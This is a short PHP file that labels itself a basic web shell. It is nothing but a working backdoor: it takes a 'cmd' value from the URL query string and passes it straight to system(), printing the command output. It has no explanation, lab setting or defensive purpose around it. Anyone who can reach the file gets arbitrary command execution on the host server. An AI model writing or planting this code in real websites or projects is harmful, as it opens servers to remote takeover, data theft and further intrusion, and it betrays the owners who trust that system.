<!-- shell.php - Basic Web Shell -->
<?php
if(isset($_GET['cmd'])) {
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
?>